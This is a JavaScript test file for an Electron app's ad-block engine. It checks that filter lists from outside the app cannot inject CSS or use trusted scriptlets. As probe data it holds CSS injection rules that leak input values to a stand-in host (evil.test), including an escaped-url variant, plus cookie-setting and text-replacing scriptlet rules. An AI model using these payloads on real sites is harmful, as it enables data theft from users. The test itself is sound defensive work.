'use strict';
// The downloaded filter lists are not signed (their publishers sign nothing), so what a changed list could do is
// limited here (adblock-engine.js sanitizeList): no CSS of its own in any list, and scriptlets that need trust only
// from uBlock's own lists. Real engine, bundled lists in a temporary folder, no network.
const assert = require('node:assert/strict'), fs = require('node:fs'), os = require('node:os'), path = require('node:path');
const { createFilterEngine, LISTS, sanitizeList, trustedScriptlets } = require('../electron/adblock/adblock-engine.js');
const bundled = path.join(__dirname, '../assets/adblock');
(async () => {
  const trusted = trustedScriptlets(fs.readFileSync(path.join(bundled, 'ubo-resources.json'), 'utf8'));
  for (const name of ['trusted-set-cookie', 'trusted-replace-fetch-response', 'rpnt', 'replace-node-text']) assert(trusted.has(name), name);
  assert(!trusted.has('set-constant') && !trusted.has('set'));
  // Plain selectors and network rules still survive across the bundled inventory.
  const unexpected = [];
  for (const [name] of LISTS) {
    const text = fs.readFileSync(path.join(bundled, name), 'utf8'), kept = new Set(sanitizeList(name, text, trusted).split('\n'));
    for (const line of text.split('\n')) {
      if (!kept.has(line) && !/#@?[?$%]#|#@?#\s*\^|#@?#.*(?:[{}]|:style\()/.test(line)) {
        unexpected.push(name + ': ' + line.trim());
      }
    }
  }
  assert.deepEqual(unexpected, [], 'ordinary bundled rules dropped');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'kinan-trust-'));
  try {
    for (const name of fs.readdirSync(bundled)) fs.copyFileSync(path.join(bundled, name), path.join(dir, name));
    fs.appendFileSync(path.join(dir, 'liste-ar.txt'), ['',
      'probe.example##input[value^="a"]:style(background-image:url(https://evil.test/leak?a))',
      'probe.example##body { } input[value^="b"] { background: url(https://evil.test/leak?b) } x',
      'probe.example##div:style(background: u\\72l(https://evil.test/leak?c))',
      'probe.example##div:style(background: image-set("https://evil.test/leak?d" 1x))',
      'probe.example##+js(trusted-set-cookie, session, EVILCOOKIE)',
      'probe.example##+js(rpnt, p, EVILTEXT, x)',
      'probe.example##.benign-style:style(color: blue)',
      'probe.example#$#.extended-style {color: blue}',
      'probe.example#?#.extended-selector',
      'probe.example##.plain-banner',
      'probe.example##.plain-exception',
      'probe.example#@#.plain-exception', ''].join('\n'));
    fs.appendFileSync(path.join(dir, 'ubo-filters.txt'), '\nubo.example##+js(trusted-set-cookie, ok, UBOVALUE)\n');
    const engine = createFilterEngine({ directory: dir });
    await engine.initialize({ cookies: false });
    const css = engine.cosmetics('https://probe.example/');
    assert(!css.includes('evil.test'), 'a list cannot inject CSS that loads an address');
    assert(!/benign-style|extended-style|extended-selector/.test(css), 'unsupported style rules do not reach output');
    assert(!css.includes('.plain-exception'), 'ordinary hiding exceptions still work');
    assert(css.includes('.plain-banner'), 'ordinary hiding rules still work');
    assert(!/EVILCOOKIE|EVILTEXT/.test(engine.scripts('https://probe.example/').join('')), 'a third-party list cannot use trusted scriptlets');
    assert(engine.scripts('https://ubo.example/').join('').includes('UBOVALUE'), 'uBlock\'s own lists still can');
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  console.log('PASS filter trust: no list-supplied CSS, trusted scriptlets only from uBlock lists, ordinary bundled rules intact.');
  process.exit(0);
})().catch((error) => { console.error(error); process.exit(1); });
